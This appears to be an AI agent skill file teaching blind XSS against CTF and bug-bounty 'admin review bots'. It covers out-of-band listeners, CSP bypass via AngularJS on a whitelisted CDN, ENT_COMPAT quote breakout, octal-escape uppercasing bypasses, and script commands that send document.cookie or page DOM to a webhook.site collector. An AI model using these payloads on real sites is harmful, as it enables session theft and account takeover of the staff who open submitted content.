---
name: offensive-blind-xss-exfil
description: "Steal an admin/reviewer's cookie (or their DOM) via blind XSS against a server-side review bot, including past a Content Security Policy. Use whenever a web target has a human-or-bot reviewer, moderator, HR/support agent, or headless browser that opens attacker-controlled content (a submitted form, ticket, status page, profile, report, comment, or feedback) — you inject once and the loot comes back out-of-band. Covers OOB listener setup (webhook.site / interactsh, and what to do when you're behind NAT), triggers that fire with no interaction (and why autofocus often fails against a headless bot), cookie/DOM/page exfiltration, CSP bypass via a whitelisted CDN that hosts AngularJS (ng-csp interpreter, focus-free ng-init gadget), and the filter bypasses these challenges lean on: strtoupper/toupper via octal escaping, htmlspecialchars ENT_COMPAT single-quote attribute breakout, and reaching the element through a named global. Reach for this on CTF 'admin bot' / 'report to admin' / 'bypass his policy and compromise his session' challenges and authorized bug-bounty blind-XSS, even when the user just says 'there's an HR reviewer', 'steal the cookies', or 'his CSP' without naming XSS."
---

# SKILL: Blind XSS → cookie / data exfiltration against a review bot

## When this applies

Authorized testing and CTF only. The giveaway pattern: **you submit something, and somebody or something else later opens it in a browser you don't control.** Common dressings:

- "HR / an agent / a moderator *manually reviews* your request / ticket / report."
- A "report to admin" or "request urgent review" button.
- A status/preview/profile page that staff view.
- A headless Chrome bot in the challenge infra (often on AWS) that visits a URL you supply.

Because the JS fires where you can't see it, this is **blind** XSS: you confirm and loot only through an **out-of-band (OOB) callback**. The description's flavor text is usually a hint — "steal some *cookies*" means literally `document.cookie`, which on these challenges frequently *is* the flag.

## The workflow

### 1. Map the sink — where does your input reappear?

Submit a benign marker with distinctive chars (`zzMARKER<b>'"&zz`) in every field, then open the page the reviewer will see and find your marker in the raw HTML. For each reflected field note **the exact context**:

- `value='...'` — single-quoted attribute → `--context attr-single`
- `value="..."` — double-quoted attribute → `--context attr-double`
- between tags / raw HTML → `--context html`

And note **what the server did to your marker**: Did `<`,`>` get escaped? Did `"` become `&quot;` but `'` survive (that's PHP `htmlspecialchars` default, **ENT_COMPAT** — the single quote is your way out)? Was everything **uppercased**? These two together are the classic CTF filter combo and both are bypassable (see below).

### 2. Confirm the reviewer actually renders your input (cheap, no JS)

Before building a real payload, prove the bot visits and renders by injecting a **CSS/image callback** that needs no JavaScript — e.g. a `background:url(<collab>)` style or an `<img src=<collab>>`. If your collaborator logs a hit, the bot is live and renders HTML. This separates "bot not firing" from "payload malformed" later, which saves a lot of flailing. (A strict CSP — `img-src 'self'`, `style-src <cdn>` — can block this passive callback; if so, you may not be able to confirm the visit until your real payload fires.)

### 2.5. Is there a CSP? Read it before building anything

Check the `content-security-policy` header. If `script-src` lacks `'unsafe-inline'`, your `<script>`/`onfocus=`/`onerror=` won't run — but if it whitelists a CDN that hosts **AngularJS** (`cdnjs.cloudflare.com`, `*.googleapis.com`, …), you bypass it by loading Angular and running an `ng-csp` template (no `eval` needed). `connect-src *` (or your host) means `fetch` exfil works once you have JS. **Against a headless review bot, prefer the focus-free `ng-init` trigger, not autofocus** (a plain headless browser has no focused window, so `autofocus` never fires). Full method, the exact gadget, and the testing gotchas (headless autofocus, Private Network Access blocking localhost exfil) are in `references/csp-bypass.md` — read it whenever a CSP is present.

### 3. Stand up an OOB listener

You need somewhere the victim browser can reach that you can read:

- **webhook.site** — make a token, exfiltrate to `https://webhook.site/<token>/c=?<loot>`, read hits via `https://webhook.site/token/<token>/requests?sorting=newest` (send `Accept: application/json`). The script's `--poll` does this.
- **interactsh** (`oast.fun`) or Burp Collaborator — when you want DNS too.
- **Your own listener** only if the target can reach you. **Check for NAT first**: find your public IP (`curl ifconfig.me`), then confirm an inbound port is actually open from outside. On a home/NAT connection it usually isn't — a locally-bound port shows up in `ss -ltnp` but is unreachable externally — so default to webhook.site/interactsh rather than burning time on a listener nobody can reach.

### 4. Build and deliver the payload

Use the bundled script (it encodes the filter bypasses for you):

```bash
python3 scripts/xss_exfil.py --collab 'https://webhook.site/<token>/c=?' \
    --context attr-single --filter upper --goal cookie
```

`--goal cookie` steals `document.cookie`; `--goal dom` exfiltrates the whole reviewer-only page (use when the flag is *on* their page, not in their cookie); `--filter upper` adds the uppercasing bypass; `--trigger img-onerror` for raw-HTML contexts where autofocus isn't available. Put the output in the field you mapped in step 1, submit, then trigger the review. Poll:

```bash
python3 scripts/xss_exfil.py --poll <token>
```

### 5. If the cookie is empty or isn't the flag — pivot

The flag may live on an HR-only page rather than in a cookie. Re-fire with `--goal dom` to exfiltrate the reviewer's rendered page, or chain a `fetch()` to an admin endpoint and exfiltrate the response. Keep the trigger and bypass the same; only the loot expression changes.

## Filter bypasses (why they work)

Full cheat-sheet with copy-paste snippets in `references/filter-bypasses.md`. The essentials:

- **Single-quoted attribute + ENT_COMPAT** (`"` escaped, `'` not): break out with `'` and *add attributes to the existing tag* rather than opening a new one: `' ID=XYZ AUTOFOCUS ONFOCUS='<js>' X='`. The trailing `X='` swallows the original closing quote so the tag stays valid.
- **Uppercasing filter** (`strtoupper`/`toupper`): JS keywords and property names are case-sensitive, so `document`/`window`/`.cookie` can't be typed. Two moves together defeat it: (a) reach the element through the **named global** `XYZ` created by `id=XYZ` (all-caps, survives uppercasing) instead of `this`/`document`; (b) write every property name as an **octal string escape** (`"\143\157\157\153\151\145"` = `"cookie"`) — `\NNN` escapes contain only digits and backslashes, which case-folding leaves untouched, and the JS engine decodes them at runtime.
- **`"` → `&quot;` inside an attribute**: harmless. The HTML parser decodes `&quot;` back to `"` *before* the JS engine sees the handler, as long as `&quot;` isn't the quote delimiting the handler itself. The script picks the handler quote and the JS-string quote to be opposites so they never collide.
- **No-interaction trigger**: `AUTOFOCUS ONFOCUS=` on an input fires the moment the page loads in a headless bot — no click, no mouseover. For raw-HTML contexts use `<IMG SRC=X ONERROR=...>`.

## Operational notes

- **Disposable infra resets**: CTF containers expire and respawn with a **new hostname**. If requests suddenly 404, assume a reset and ask the user for the new URL before debugging the payload.
- **Third-party exfil**: webhook.site/interactsh are fine for disposable CTF loot. For real engagements, prefer a listener you control and never route a real user's live session cookie through a public service.
- **Keep the subject/explanation fields plausible** — the bot may be instructed (or a human may be prompted) to ignore obviously junk requests.

## Self-check
`python3 scripts/xss_exfil.py --selfcheck` verifies the uppercasing payload is all-caps-safe and the breakout/quoting is well-formed.
